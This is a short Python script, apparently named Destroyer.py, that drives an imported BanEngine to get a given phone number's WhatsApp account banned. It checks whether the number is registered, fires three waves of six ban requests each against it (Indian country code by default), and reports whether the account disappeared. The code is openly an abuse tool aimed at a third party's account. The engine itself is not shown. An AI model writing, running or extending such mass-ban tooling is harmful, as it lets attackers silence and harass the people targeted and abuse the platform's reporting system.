"""
Destroyer.py - multi-pass max-pressure ban.
Verdict = real existence flip from v.whatsapp.net.
"""

from Ban import BanEngine


def destroy(number: str, cc: str = "91") -> dict:
    eng = BanEngine()
    before = eng.check_exists(number, cc)
    waves = [eng.request_ban(number, cc, rounds=6) for _ in range(3)]
    after = eng.check_exists(number, cc)
    return {
        "number": number,
        "cc": cc,
        "exists_before": before,
        "exists_after": after,
        "banned": bool(before) and not bool(after),
        "waves": waves,
    }
